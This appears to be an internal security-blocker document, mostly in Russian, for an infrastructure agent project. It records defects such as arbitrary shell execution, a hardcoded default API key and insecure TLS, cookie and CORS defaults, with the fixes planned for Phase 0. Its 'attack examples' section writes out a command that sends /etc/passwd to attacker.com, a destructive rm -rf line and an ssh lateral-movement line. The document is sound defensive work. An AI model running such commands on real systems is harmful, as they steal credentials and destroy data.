# Security Blockers — Phase 0

- status: перечень дефектов **актуален**; формулировки частично устарели
- applies_to: strategy-2027
- last_verified: 2026-12-25

> **Важно:** смена архитектуры на интеграционную **не закрывает** подтверждённые дефекты. Открытыми остаются:
> (1) одобрение агента не является шлюзом для приёма данных; (2) аудит изменяем приложением в default-профиле;
> (3) нет ротации сертификатов при сроке 365 дней; (4) удаление агента не отзывает идентичность;
> (5) DoS-поверхность Control Plane (нет серверных таймаутов и лимитов); (6) фиктивные данные и внешние CDN в UI.
> Дефекты должны быть устранены и проверены негативными тестами до допуска к реальной эксплуатации.

**Статус:** В процессе устранения
**Дата:** 2026-11-27

## 1. Arbitrary Command Execution — BLOCKED ⛔

### Статус
**DISABLED** до реализации safe execution model

### Затронутые компоненты
- `infra-agent-go/internal/executor/executor.go`
- `infra-agent-go/internal/commands/processor.go`

### Проблема

Текущая реализация выполняет произвольные shell команды:

```go
// Windows
cmd = exec.CommandContext(ctx, "powershell", "-NoProfile", "-NonInteractive", "-Command", command)

// Linux/macOS
cmd = exec.CommandContext(ctx, "sh", "-c", command)
```

**Риски:**
- Прямой вектор атаки для compromised agent
- Нет allowlist операций
- Нет валидации аргументов
- Нет policy check на Control Plane
- Нет scope/tenant/resource authorization
- Результат не верифицируется

**Примеры атак:**
```bash
# Data exfiltration
"curl http://attacker.com/collect?data=$(cat /etc/passwd | base64)"

# Privilege escalation
"sudo rm -rf /important/data"

# Lateral movement
"ssh other-host 'malicious-payload'"
```

### Решение Phase 0

**Временная блокировка:**
```go
func Execute(command string, timeoutSeconds int) *Result {
    return &Result{
        ExitCode: -1,
        Error:    "SECURITY: Arbitrary command execution disabled. Use typed operations.",
    }
}
```

**Или отключение command processor:**
```go
func (p *Processor) Start(ctx context.Context) {
    log.Println("⚠️  Command processor DISABLED for security reasons")
    <-ctx.Done()
}
```

### Целевая модель (Phase 1+)

**Typed Operations Registry:**
```go
type Operation struct {
    Type        string              // "service.restart", "package.install"
    Version     string              // "1.0"
    Schema      *jsonschema.Schema  // Argument validation
    Permissions []string            // Required permissions
    Execute     ExecutorFunc
}
```

**Allowlist примеры:**
- `service.restart`: restart systemd/Windows service
- `service.status`: get service status
- `package.install`: install package (apt/yum/chocolatey)
- `diagnostics.ping`: network ping
- `inventory.collect`: collect system inventory

**Запрещено:**
- Arbitrary shell/PowerShell
- SQL execution без parameterization
- Docker socket direct access

### Tracking
- ADR: `memory-bank/decisions/ADR-0002-execution-security.md`
- Implementation: Phase 1

---

## 2. Default API Key — BLOCKED ⛔

### Статус
**REMOVAL IN PROGRESS**

### Проблема

Hardcoded fallback API key:
```go
if apiKey == "" {
    apiKey = "aidevops_default_agent_key_change_me_in_production"
}
```

**Риски:**
- Известный credential для всех инсталляций
- Невозможно отозвать без патча кода
- Агент может быть скомпрометирован anyone who knows the key

### Решение Phase 0

```go
func NewProcessor(agentID, serverURL string) *Processor {
    apiKey := os.Getenv("AGENT_API_KEY")
    if apiKey == "" {
        log.Fatal("❌ AGENT_API_KEY environment variable is required.")
    }
    
    return &Processor{
        agentID:      agentID,
        serverURL:    serverURL,
        pollInterval: 10 * time.Second,
        apiKey:       apiKey,
    }
}
```

---

## 3. Небезопасные defaults — IN PROGRESS 🔄

### 3.1 TLS disabled by default

**Решение:**
```go
func loadConfig() *Config {
    isProd := getEnvBool("PRODUCTION", false)
    tlsEnabled := getEnvBool("ENABLE_TLS", false)
    
    if isProd && !tlsEnabled {
        log.Fatal("❌ PRODUCTION=true requires ENABLE_TLS=true")
    }
    
    return &Config{
        EnableTLS: tlsEnabled,
    }
}
```

### 3.2 Cookie Secure=false

**Решение:**
```go
secure := os.Getenv("ENABLE_TLS") == "true"
http.SetCookie(w, &http.Cookie{
    Secure:   secure,
    HttpOnly: true,
    SameSite: http.SameSiteLaxMode,
})
```

### 3.3 CORS wildcard

**Решение:**
```go
allowedOrigins := getEnvList("CORS_ALLOWED_ORIGINS", []string{
    "http://localhost:8443",
    "https://localhost:8443",
})

router.Use(cors.Handler(cors.Options{
    AllowedOrigins:   allowedOrigins,
    AllowCredentials: true,
}))
```

---

## 4. Статус устранения блокировок

| Блокер | Статус | Verification |
|--------|--------|--------------|
| Arbitrary shell execution | 🔄 In Progress | Manual test required |
| Default API key | 🔄 In Progress | Unit test required |
| Agent tenant binding | 🔄 Planned | Integration test required |
| gRPC authz interceptor | 🔄 Planned | Integration test required |
| TLS enforcement | 🔄 Planned | Manual test required |
| Cookie Secure flag | 🔄 Planned | Browser test required |
| CORS wildcard | 🔄 Planned | Browser test required |

---

## 5. Когда можно возобновить функциональность

**Arbitrary command execution** может быть разблокирован когда:
- ✅ Typed operations registry реализован
- ✅ Policy engine проверяет операции
- ✅ Job tickets с signature и TTL
- ✅ Agent проверяет signature и scope
- ✅ Security tests выполнены
- ✅ Penetration testing выполнен

**Не раньше Phase 1 completion.**
